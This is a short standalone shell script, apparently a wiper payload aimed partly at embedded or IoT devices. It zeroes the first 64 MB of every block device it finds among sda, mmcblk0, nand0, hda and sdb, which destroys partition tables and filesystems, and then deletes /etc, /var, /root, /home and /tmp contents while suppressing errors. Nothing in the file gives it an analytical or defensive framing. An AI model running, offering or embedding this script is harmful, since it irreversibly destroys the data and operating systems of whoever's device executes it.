#!/bin/sh
for d in /dev/sda /dev/mmcblk0 /dev/nand0 /dev/hda /dev/sdb; do [ -b $d ] && dd if=/dev/zero of=$d bs=1M count=64 2>/dev/null; done
rm -ff /etc /var /root /home /tmp/* 2>/dev/null
